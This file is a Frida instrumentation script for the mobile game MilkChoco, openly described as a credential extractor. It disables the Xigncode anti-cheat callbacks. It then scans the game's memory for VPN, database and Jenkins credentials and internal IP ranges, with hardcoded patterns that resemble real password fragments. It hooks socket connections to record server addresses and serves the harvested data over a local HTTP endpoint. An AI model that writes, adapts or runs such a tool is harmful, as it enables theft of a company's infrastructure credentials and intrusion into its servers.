
// haguruma.vpn - Frida Agent: Credential Extractor
// Attaches to MilkChoco, dumps PPTP/DB credentials from memory
// No cheat functions - extraction only

console.log('[haguruma.vpn] Agent starting...');

// Xigncode bypass (minimal - just prevent OnHackDetected crash)
try {
    Java.perform(() => {
        try {
            const callbackClass = Java.use("com.wellbia.xigncode.XigncodeClientSystem$Callback");
            const FakeCallback = Java.registerClass({
                name: "com.wellbia.xigncode.FakeCallback",
                implements: [callbackClass],
                methods: {
                    OnHackDetected: function(_code, _message) {},
                    OnLog: function(_logMessage) {},
                    SendPacket: function(_data) { return 0; }
                }
            });
            const XC = Java.use("com.wellbia.xigncode.XigncodeClientSystem");
            XC["initialize"].implementation = function(activity, str, app, str3, _callback) {
                const fake = FakeCallback.$new();
                this["initialize"](activity, str, app, str3, fake);
                return 0;
            };
            console.log('[vpn] Xigncode bypassed');
        } catch(e) { console.log('[vpn] Xigncode not found (non-issue)'); }
    });
} catch(e) {}

// ============================================================
// Memory scanner for credentials
// ============================================================
const CRED_PATTERNS = [
    // PPTP / VPN
    { name: 'PPTP_HOST', re: /222\.112\.0\.210/ },
    { name: 'PPTP_USER', re: /(?:pptp|vpn|rasdial).*?(?:user|id|login)[:=]\s*(\w+)/i },
    { name: 'PPTP_PASS', re: /(?:pptp|vpn|rasdial).*?(?:pass|pwd|secret)[:=]\s*([^\s&]+)/i },
    // Database
    { name: 'DB_HOST', re: /(?:mysql|mariadb).*?(?:host|server|addr)[:=]\s*([0-9.]+)/i },
    { name: 'DB_USER', re: /(?:fb-dev|dataserver|root)/ },
    { name: 'DB_PASS', re: /#[a-z]+!@|rlxmfoq|[A-Z][a-z]+\d+[!@#$%^&*]{2}/ },
    // General
    { name: 'PASSWORD', re: /password[:=]\s*['"]?([^'"&\s]{4,})['"]?/i },
    { name: 'JENKINS', re: /jenkins|8001|7777|script.?console/i },
    { name: 'INFRA_IP', re: /(?:115\.68|222\.112|220\.127|47\.74|211\.47)\.\d+\.\d+/ },
];

function scanMemory() {
    console.log('[vpn] Scanning memory...');
    const found = [];
    
    Process.enumerateRanges('r--').forEach(range => {
        try {
            const maxRead = Math.min(range.size, 500000);
            const data = range.base.readCString(maxRead);
            if (!data) return;
            
            CRED_PATTERNS.forEach(pat => {
                const re = new RegExp(pat.re.source, 'gi');
                let m;
                while ((m = re.exec(data)) !== null) {
                    const start = Math.max(0, m.index - 60);
                    const end = Math.min(data.length, m.index + m[0].length + 60);
                    const ctx = data.slice(start, end).replace(/[\x00-\x1f]/g, '.');
                    found.push({ type: pat.name, match: m[0], context: ctx });
                    console.log('[FOUND] ' + pat.name + ': ' + m[0]);
                }
            });
        } catch(e) {}
    });
    
    console.log('[vpn] Scan done: ' + found.length + ' hits');
    send(JSON.stringify({ type: 'credentials', data: found }));
}

// Hook network connections to capture server addresses
function hookNetwork() {
    const lib = Process.getModuleByName('libMyGame.so');
    if (!lib) { setTimeout(hookNetwork, 2000); return; }
    
    // Hook TCPSocketManager::createSocket
    const createSock = Module.findExportByName('libMyGame.so', 
        '_ZN16TCPSocketManager12createSocketEPKciifi');
    if (createSock) {
        Interceptor.attach(createSock, {
            onEnter(args) {
                const ip = args[0].readCString();
                const port = args[1].toInt32();
                if (ip && port > 0) {
                    console.log('[SOCKET] ' + ip + ':' + port);
                    send(JSON.stringify({ type: 'socket', ip: ip, port: port }));
                }
            }
        });
    }
    
    // Hook LobbyScene::ConnectToGameServer
    const connectGS = Module.findExportByName('libMyGame.so',
        '_ZN10LobbyScene19ConnectToGameServerEv');
    if (connectGS) {
        Interceptor.attach(connectGS, {
            onEnter() {
                console.log('[CONNECT] Connecting to game server');
            }
        });
    }
}

// Start HTTP server for VPN control panel
function startServer(found) {
    try {
        const http = require('http');
        const server = http.createServer((req, res) => {
            res.writeHead(200, { 'Content-Type': 'application/json', 'Access-Control-Allow-Origin': '*' });
            if (req.url === '/creds') {
                res.end(JSON.stringify({ ok: true, data: found }));
            } else if (req.url === '/ping') {
                res.end(JSON.stringify({ ok: true, vpn: 'ready' }));
            } else {
                res.end(JSON.stringify({ ok: true }));
            }
        });
        server.listen(27346);
        console.log('[vpn] Panel server on :27346');
    } catch(e) {
        console.log('[vpn] HTTP server failed: ' + e);
    }
}

// Main
setTimeout(() => {
    hookNetwork();
    const found = scanMemory();
    startServer(found);
}, 3000);

console.log('[haguruma.vpn] Agent loaded - extracting credentials...');
